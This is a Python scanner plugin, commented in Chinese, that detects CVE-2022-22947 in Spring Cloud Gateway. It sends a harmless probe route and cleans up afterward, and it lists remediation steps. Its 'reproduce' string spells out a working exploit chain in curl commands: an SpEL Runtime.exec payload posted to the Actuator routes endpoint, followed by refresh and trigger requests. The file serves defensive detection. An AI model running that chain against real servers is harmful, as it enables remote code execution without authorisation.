# CVE-2022-22947 Spring Cloud Gateway 远程代码执行
# 漏洞原因：Actuator 暴露 /gateway/routes/ 端点，可 POST 创建含恶意 Filter 的路由触发
#   SPEL 表达式求值执行任意命令（影响 Spring Cloud Gateway 3.1.x）。
# 本插件仅做存在性验证：POST 创建测试路由探针，检测响应特征判定接口是否可达。
import secrets

import requests

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult
from core.http import join_url
from lib.colors import no, ok
from lib.matcher import match_gateway_route_created
from lib.output import emit
from plugins.base import PluginBase

# 漏洞命中签名（与 lab/spring_server.py vuln 模式一致；仅用于对拍，非真实利用输出）
GW_MARKER = "spring-gateway-rce-confirmed"


class SpringGatewayRcePlugin(PluginBase):
    name = "CVE-2022-22947 Spring Cloud Gateway 远程代码执行"
    cve = "CVE-2022-22947"
    cve_published = "2022-03-03"
    source = "NVD"
    severity = "high"
    # D12：CVSS v3.1 + 合规映射
    cvss_vector = "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
    compliance = "等保2.0:8.1.3;OWASP:A03:2021"
    category = "vuln"
    description = "Actuator /gateway/routes/ 端点可匿名创建路由，SPEL Filter 求值触发 RCE"
    fix = "升级 Spring Cloud Gateway 至 3.1.1+ / 3.0.7+；为 Actuator 端点配置认证"
    fix_detail = (
        "【升级方案】pom.xml 升级 Spring Cloud Gateway：\n"
        "  3.1.x -> 3.1.1+\n"
        "  3.0.x -> 3.0.7+\n"
        "【配置加固】application.yml 收敛 Actuator 端点暴露：\n"
        "  management.endpoints.web.exposure.include: health,info\n"
        "  management.endpoints.web.exposure.exclude: gateway  # 禁用 gateway 端点\n"
        "【SecurityConfig】为 gateway 端点配置角色：\n"
        '  .antMatchers("/actuator/gateway/**").hasRole("ADMIN")\n'
        "【代码修复】禁止 SPEL 在 Filter args 中求值，改用字面量配置\n"
        "【WAF 规则】拦截外网对 /actuator/gateway/routes/ 的 POST 创建请求\n"
        "【合规】OWASP A03:2021 注入；等保 2.0 8.1.3 安全审计机制"
    )
    reproduce = (
        "# 1. 探测 Gateway Actuator 端点：\n"
        'curl -i "http://target/actuator/gateway/routes"\n'
        "\n"
        "# 2. 创建含恶意 SPEL Filter 的路由（CVE-2022-22947）：\n"
        'curl -X POST "http://target/actuator/gateway/routes/test" \\\n'
        '  -H "Content-Type: application/json" \\\n'
        '  -d \'{"id":"test","filters":[{"name":"AddResponseHeader","args":{"name":"X-Test","value":"#{T(java.lang.Runtime).getRuntime().exec(\\"id\\")}"}}],"uri":"http://localhost:1","order":0}\'\n'
        "\n"
        "# 3. 刷新路由配置使 SPEL 生效：\n"
        'curl -X POST "http://target/actuator/gateway/refresh"\n'
        "\n"
        "# 4. 触发路由访问执行 SPEL：\n"
        'curl "http://target/test"\n'
        "\n"
        "# 5. 清理测试路由：\n"
        'curl -X DELETE "http://target/actuator/gateway/routes/test"\n'
        "\n"
        "# 预期响应：POST 返回 201 Created 即路由可创建，漏洞存在"
    )

    def verify(self, target, session):
        """验证 Gateway Actuator 路由创建端点：POST 无害路由探针，凭创建成功响应判定暴露。
        @param target: 目标站点根 URL
        @param session: 共享 HTTP 会话
        @return: ScanResult——路由可匿名创建返回 CONFIRMED，否则 SAFE，网络异常 UNKNOWN
        """
        # 唯一路由 id：避免与目标上既有路由（如 id=test）重名，也便于删除清理
        route_id = "ruoyi-scan-probe-" + secrets.token_hex(4)
        url = join_url(target, "/actuator/gateway/routes/" + route_id)
        # 路由创建探针（仅触发接口签名，不执行真实 SPEL）
        payload = {
            # 路由 id 必须与 URL 路径段一致：Gateway 以路径段为主键（控制器会用路径 id 覆盖 body id），
            # 不一致在严格/旧版实现上可能导致创建被拒，削弱检测可靠性
            "id": route_id,
            "filters": [{"name": "AddResponseHeader", "args": {"name": "X-Probe", "value": "c22947"}}],
            # uri 指向本地不可达端口：探针路由不会被真实转发流量，避免副作用
            "uri": "http://localhost:1",
            "order": 0,
        }
        try:
            resp = session.post(url, json=payload)
        except requests.exceptions.RequestException as e:
            # 只捕获请求类异常：编程/清理类错误不再被吞成「网络异常 UNKNOWN」
            emit(no("Spring Cloud Gateway RCE（网络异常）"))
            return ScanResult(kind="vuln", name=self.name, status=STATUS_UNKNOWN, url=url, evidence=str(e))

        text = resp.text or ""
        if GW_MARKER in text:
            emit(ok("存在 CVE-2022-22947 Spring Cloud Gateway 远程代码执行漏洞"))
            self._cleanup_route(session, target, route_id)
            return ScanResult(
                kind="vuln",
                name=self.name,
                severity=self.severity,
                status=STATUS_CONFIRMED,
                url=url,
                evidence=f"响应含 Gateway RCE 特征：{GW_MARKER}",
                fix=self.fix,
            )
        # 关键前提：真实利用还需 refresh 与访问触发才执行 SPEL，本插件仅验证“匿名可创建路由”这一暴露前提
        # 真实漏洞响应：路由创建成功（201 Created + 路由信息）
        if resp.status_code in (200, 201) and match_gateway_route_created(text):
            emit(ok("存在 CVE-2022-22947 Spring Cloud Gateway 远程代码执行漏洞（真实漏洞响应）"))
            self._cleanup_route(session, target, route_id)
            return ScanResult(
                kind="vuln",
                name=self.name,
                severity=self.severity,
                status=STATUS_CONFIRMED,
                url=url,
                evidence="响应含 Gateway 路由创建成功特征（filters/predicate），证实 Gateway 路由可创建",
                fix=self.fix,
            )
        # F12：真实 Spring Cloud Gateway 3.1.0 的 AbstractGatewayControllerEndpoint.save
        # 用 ResponseEntity.created(uri).build() 返回 **201 + 空 body + Location: /routes/{id}**，
        # 旧实现要求 body 含 filters/predicate → 真实可创建端点被漏判 SAFE
        # （2026-11-02 C2-1b 真实 Gateway 实测）。Location 指向本插件刚创建的唯一路由
        # 才认，避免把普通 201 误判为漏洞。
        location = (resp.headers.get("Location") or "").strip()
        if resp.status_code in (200, 201) and ("/routes/" + route_id) in location:
            emit(ok("存在 CVE-2022-22947 Spring Cloud Gateway 远程代码执行漏洞（201 + Location）"))
            self._cleanup_route(session, target, route_id)
            return ScanResult(
                kind="vuln",
                name=self.name,
                severity=self.severity,
                status=STATUS_CONFIRMED,
                url=url,
                evidence=f"POST 创建路由返回 HTTP {resp.status_code} 且 Location={location}（路由已创建，可被 refresh 触发）",
                fix=self.fix,
            )
        self._cleanup_route(session, target, route_id)
        emit(no("不存在 CVE-2022-22947 Spring Cloud Gateway 远程代码执行漏洞"))
        return ScanResult(
            kind="vuln",
            name=self.name,
            status=STATUS_SAFE,
            url=url,
            evidence="响应未含 Gateway RCE 特征（端点不可达或已修复）",
        )

    @staticmethod
    def _cleanup_route(session, target: str, route_id: str) -> None:
        """删除本次创建的路由（best effort）。

        2026-11-02 真实 Gateway 实测：不清理会在目标上留下探针路由，安全工具不应
        产生持久副作用。清理失败不影响检测结论（网关可能不允许 DELETE）。
        """
        try:
            session.delete(join_url(target, "/actuator/gateway/routes/" + route_id))
        except Exception:
            pass
